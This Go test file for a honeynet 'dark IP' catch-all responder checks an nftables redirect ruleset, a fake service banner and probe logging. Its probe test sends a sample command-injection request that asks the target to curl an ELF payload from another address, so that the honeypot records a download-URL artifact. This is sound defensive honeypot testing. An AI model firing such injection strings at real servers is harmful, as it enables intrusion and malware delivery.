package darkip

import (
	"context"
	"io"
	"net"
	"net/netip"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/honeynet/honeynet/internal/agent/protocol"
)

func TestBuildCatchAllNftRulesetStrictDarkIPScope(t *testing.T) {
	v4 := netip.MustParsePrefix("198.51.100.42/32")
	v6 := netip.MustParsePrefix("2001:db8:42::1/128")
	ruleset := buildCatchAllNftRuleset([]netip.Prefix{v4, v6}, 49152, []int{22, 80, 443})

	for _, want := range []string{
		"table inet honeynet_darkip_catchall",
		"set dark_ips",
		"198.51.100.42/32",
		"set dark_ips6",
		"2001:db8:42::1/128",
		"ip daddr @dark_ips tcp dport != { 22, 443, 80 } meta l4proto tcp tproxy ip to 127.0.0.1:49152 accept",
		"ip6 daddr @dark_ips6 tcp dport != { 22, 443, 80 } meta l4proto tcp tproxy ip6 to [::1]:49152 accept",
	} {
		if !strings.Contains(ruleset, want) {
			t.Fatalf("ruleset missing %q:\n%s", want, ruleset)
		}
	}
}

func TestCatchAllResponderHandshakeProbeBannerArtifactsAndShutdown(t *testing.T) {
	dir := t.TempDir()
	fb := &fakeBackend{}
	events := make(chan protocol.Event, 8)

	mgr, err := NewWithBackend(dir, "node-1", fb, func(ev protocol.Event) {
		events <- ev
	}, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer mgr.Shutdown()

	cmd := protocol.DarkIPApply{
		NodeID:   "node-1",
		Revision: 1,
		Leases: []protocol.DarkIPTarget{{
			LeaseID:   "lease-1",
			DomainID:  "dom-1",
			IP:        "198.51.100.42",
			PrefixLen: 32,
			Mode:      protocol.DarkIPModeL3Sinkhole,
		}},
	}
	cfg := CatchAllConfig{
		Enabled:       true,
		Banner:        "220 Service Ready\r\n",
		BindAddress:   "127.0.0.1",
		FallbackPorts: []int{0}, // ephemeral free port
		ReadTimeout:   300 * time.Millisecond,
		MaxProbeBytes: 2048,
	}

	receipt := mgr.ApplyWithCatchAll(context.Background(), cmd, "ref-1", cfg)
	if !receipt.Success {
		t.Fatalf("ApplyWithCatchAll failed: %#v", receipt)
	}
	ports := mgr.CatchAllBoundPorts()
	if len(ports) != 1 || ports[0] == 0 {
		t.Fatalf("CatchAllBoundPorts() = %v, want 1 ephemeral port", ports)
	}

	conn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(ports[0])), time.Second)
	if err != nil {
		t.Fatalf("dial catch-all port: %v", err)
	}
	defer conn.Close()

	probePayload := "GET /stage?cmd=curl+http://198.51.100.99/p.elf HTTP/1.1\r\nHost: 198.51.100.42:9443\r\n\r\n"
	if _, err := io.WriteString(conn, probePayload); err != nil {
		t.Fatal(err)
	}
	if tcpConn, ok := conn.(*net.TCPConn); ok {
		_ = tcpConn.CloseWrite()
	}

	_ = conn.SetReadDeadline(time.Now().Add(2 * time.Second))
	banner, err := io.ReadAll(conn)
	if err != nil {
		t.Fatalf("read banner: %v", err)
	}
	if string(banner) != "220 Service Ready\r\n" {
		t.Fatalf("banner = %q, want %q", string(banner), "220 Service Ready\r\n")
	}

	select {
	case ev := <-events:
		if ev.EventType != DarkIPCatchAllEvent {
			t.Fatalf("EventType = %q, want %q", ev.EventType, DarkIPCatchAllEvent)
		}
		if ev.Src.IP == "" || ev.Dst.IP == "" || ev.Dst.Port != ports[0] {
			t.Fatalf("unexpected endpoints: src=%+v dst=%+v", ev.Src, ev.Dst)
		}
		if ev.Payload["banner_sent"] != true {
			t.Fatalf("expected banner_sent=true: %#v", ev.Payload)
		}
		if ev.Payload["probe_bytes"] != len(probePayload) {
			t.Fatalf("probe_bytes = %v, want %d", ev.Payload["probe_bytes"], len(probePayload))
		}
		arts, ok := ev.Payload["artifacts"].([]map[string]any)
		if !ok || len(arts) == 0 || arts[0]["kind"] != "download_url" {
			t.Fatalf("expected download_url artifact in catch-all probe: %#v", ev.Payload)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for darkip_catchall_probe event")
	}

	// Disabling catch-all tears down the bound port cleanly.
	receipt2 := mgr.ApplyWithCatchAll(context.Background(), cmd, "ref-2", CatchAllConfig{Enabled: false})
	if !receipt2.Success {
		t.Fatalf("disable catch-all failed: %#v", receipt2)
	}
	if remaining := mgr.CatchAllBoundPorts(); len(remaining) != 0 {
		t.Fatalf("expected 0 bound ports after disable, got %v", remaining)
	}
}
